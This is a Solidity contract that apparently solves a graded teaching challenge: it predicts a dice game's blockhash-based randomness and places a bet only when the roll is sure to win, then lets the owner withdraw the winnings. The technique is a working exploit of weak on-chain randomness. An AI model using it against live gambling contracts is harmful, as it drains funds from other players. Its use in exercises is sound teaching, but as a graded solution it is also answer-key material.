pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public immutable diceGame;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    receive() external payable { }

    ///////////////////
    /// Functions /////
    ///////////////////

    function riggedRoll() external {
        uint256 required = 0.002 ether;
        uint256 available = address(this).balance;
        if (available < required) revert NotEnoughETH(required, available);

        bytes32 prevHash = blockhash(block.number - 1);
        uint256 roll = uint256(keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()))) % 16;
        if (roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{value: required}();
    }

    function withdraw(address payable recipient, uint256 amount) external onlyOwner {
        uint256 available = address(this).balance;
        if (amount > available) revert InsufficientBalance(amount, available);
        (bool sent,) = recipient.call{value: amount}("");
        require(sent, "ETH transfer failed");
    }
}
